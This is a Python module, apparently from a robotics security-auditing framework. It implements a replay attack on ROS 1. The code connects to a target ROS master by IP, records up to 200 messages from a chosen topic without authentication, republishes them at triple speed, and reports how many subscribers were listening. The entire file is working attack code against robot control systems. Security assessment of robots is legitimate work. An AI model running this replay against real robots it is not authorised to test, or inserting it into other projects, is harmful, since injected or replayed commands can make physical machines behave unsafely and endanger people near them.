"""
ros1_replay_attack: records messages from a ROS 1 topic and republishes them at
accelerated speed to demonstrate replay vulnerability — ROS 1 counterpart
to ros_replay_attack (ROS 2 worker). Same parameter interface and
acceleration factor (3x) for comparability across both workers.
"""
from __future__ import annotations

import json
import os
import time

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams, install_graceful_sigterm

_MAX_RECORDED_MESSAGES = 200


class ROS1ReplayAttackModule(AttackModule):
    MODULE_NAME = "ros1_replay_attack"
    ROS_VERSION = "1"
    PHASE = "exploit"
    DEFAULT_DURATION = 30
    DESCRIPTION = "Records and republishes ROS 1 messages; reports visible subscribers without verifying processing."
    REQUIRED_PARAMS = ["topic", "message_type"]
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.topic:
            raise ValueError("Required parameter 'topic'")
        if not params.message_type:
            raise ValueError("Required parameter 'message_type'")

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rospy
        import rostopic

        master_uri = params.master_uri or f"http://{params.target_ip}:11311"
        os.environ["ROS_MASTER_URI"] = master_uri

        topic = params.topic
        msg_type_str = params.message_type
        record_seconds = min(params.duration_seconds // 2, 15)
        replay_speed = 3.0  # 3x faster — parity with ros_replay_attack (ROS 2)

        self.log.info(
            f"Recording topic {topic} ({msg_type_str}) for {record_seconds}s "
            f"(master={master_uri})..."
        )

        findings: list[Finding] = []
        evidence = {
            "topic": topic,
            "message_type": msg_type_str,
            "recorded_count": 0,
            "record_duration_seconds": record_seconds,
            "replay_speed": replay_speed,
            "replayed_count": 0,
        }

        try:
            msg_class, real_topic, _ = rostopic.get_topic_class(topic, blocking=True)
        except Exception as e:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary=f"Could not resolve the type of '{topic}': {e}",
                findings=[], success=False, error_message=str(e),
            )
        if msg_class is None:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.LOW,
                summary=f"Topic '{topic}' not advertised by the master",
                findings=[Finding(
                    title=f"No publishers for '{topic}'",
                    description="rostopic.get_topic_class returned None — no publishers found.",
                    evidence=f"master_uri={master_uri}", severity=Severity.LOW,
                )],
                success=True,
            )

        recorded: list[tuple[float, object]] = []

        def _cb(msg):
            if len(recorded) < _MAX_RECORDED_MESSAGES:
                recorded.append((time.time(), msg))

        rospy.init_node("rosario_replay_recorder", anonymous=True, disable_signals=True)
        install_graceful_sigterm("recording cancelled")
        sub = rospy.Subscriber(real_topic or topic, msg_class, _cb, queue_size=_MAX_RECORDED_MESSAGES)
        try:
            start = time.time()
            last_pct = -5
            # Phase 1: recording (0% → 50%)
            while time.time() - start < record_seconds and not rospy.is_shutdown():
                rospy.rostime.wallsleep(0.1)
                elapsed = time.time() - start
                pct = int(100 * elapsed / max(record_seconds, 1))
                if pct - last_pct >= 5:
                    self.log.progress(0.5 * elapsed / record_seconds, f"grabando · {len(recorded)} msgs")
                    last_pct = pct
        finally:
            try:
                sub.unregister()
            except Exception:
                pass

        self.log.progress(0.5, "starting replay")
        self.log.info(f"Recorded {len(recorded)} messages")
        evidence["recorded_count"] = len(recorded)

        if not recorded:
            findings.append(
                Finding(
                    title=f"No messages received on {topic}",
                    description="The topic has no active publishers or emitted no messages during the recording period.",
                    evidence=f"topic={topic}, duration={record_seconds}s",
                    severity=Severity.INFO,
                )
            )
            return AuditReportSchema(
                session_id=params.audit_session_id,
                module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary=f"No messages recorded on {topic}.",
                findings=findings,
                raw_output=json.dumps(evidence, indent=2),
                success=True,
            )

        findings.append(
            Finding(
                title=f"Topic {topic} recorded: {len(recorded)} messages",
                description=f"Recorded {len(recorded)} messages from topic '{topic}' without authentication. "
                            f"Any node registered with the master can capture the full stream.",
                evidence=f"type: {msg_type_str}, duration: {record_seconds}s",
                severity=Severity.HIGH,
            )
        )

        self.log.warning(f"[REPLAY] Republishing {len(recorded)} messages at {replay_speed}x...")
        pub = rospy.Publisher(real_topic or topic, msg_class, queue_size=10)
        # Allow time for TCPROS to connect to existing subscribers
        # before starting to publish — otherwise the first messages are lost.
        time.sleep(0.5)

        replayed_count = 0
        max_subs = 0
        try:
            if len(recorded) > 1:
                base_time = recorded[0][0]
                replay_start = time.time()
                total = len(recorded)
                last_step = 0
                for idx, (ts, msg) in enumerate(recorded):
                    target_elapsed = (ts - base_time) / replay_speed
                    actual_elapsed = time.time() - replay_start
                    wait = target_elapsed - actual_elapsed
                    if wait > 0:
                        time.sleep(wait)
                    pub.publish(msg)
                    replayed_count += 1
                    max_subs = max(max_subs, pub.get_num_connections())
                    step = (idx + 1) * 20 // total
                    if step > last_step:
                        self.log.progress(0.5 + 0.5 * (idx + 1) / total, f"replay · {idx+1}/{total}")
                        last_step = step
            else:
                pub.publish(recorded[0][1])
                replayed_count = 1
                max_subs = pub.get_num_connections()
            self.log.progress(1.0, "finished")
        finally:
            try:
                pub.unregister()
            except Exception:
                pass

        evidence["replayed_count"] = replayed_count
        evidence["max_subscribers_observed"] = max_subs

        self.log.warning(f"[REPLAY] {replayed_count} messages replayed on {topic}")

        # CRITICAL/confirmed only if at least one subscriber was connected during replay
        # (same gate as ros1_inject/ros2_inject through run_publish_loop) — republishing without
        # receivers shows that the topic is writable, not that it has a real impact.
        if max_subs > 0:
            severity = Severity.HIGH
            confidence = "likely"
            replay_desc = (
                f"Replayed {replayed_count} recorded messages at {replay_speed}x speed on "
                f"'{topic}' and detected {max_subs} connected subscriber(s). Receipt or "
                "a state change on the robot was not verified."
            )
        else:
            severity = Severity.LOW
            confidence = "potential"
            replay_desc = (
                f"Replayed {replayed_count} recorded messages on '{topic}', but no "
                "subscribers were observed; this does not demonstrate remote acceptance."
            )

        findings.append(
            Finding(
                title=f"Replay attack on {topic}: {replayed_count} messages replayed"
                      + (" (subscriber detected; effect not verified)" if max_subs > 0 else " (no subscribers observed)"),
                description=replay_desc,
                evidence=f"speed={replay_speed}x, replayed={replayed_count}, max_subs={max_subs}, topic={topic}",
                severity=severity,
                confidence=confidence,
            )
        )

        self.log.success(f"Replay attack complete: {replayed_count} messages replayed")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=f"Replay: recorded {len(recorded)}, replayed {replayed_count} messages on {topic} at {replay_speed}x "
                    f"({'subscriber detected; effect not verified' if max_subs > 0 else 'no subscribers observed'}).",
            findings=findings,
            raw_output=json.dumps(evidence, indent=2),
            success=True,
        )
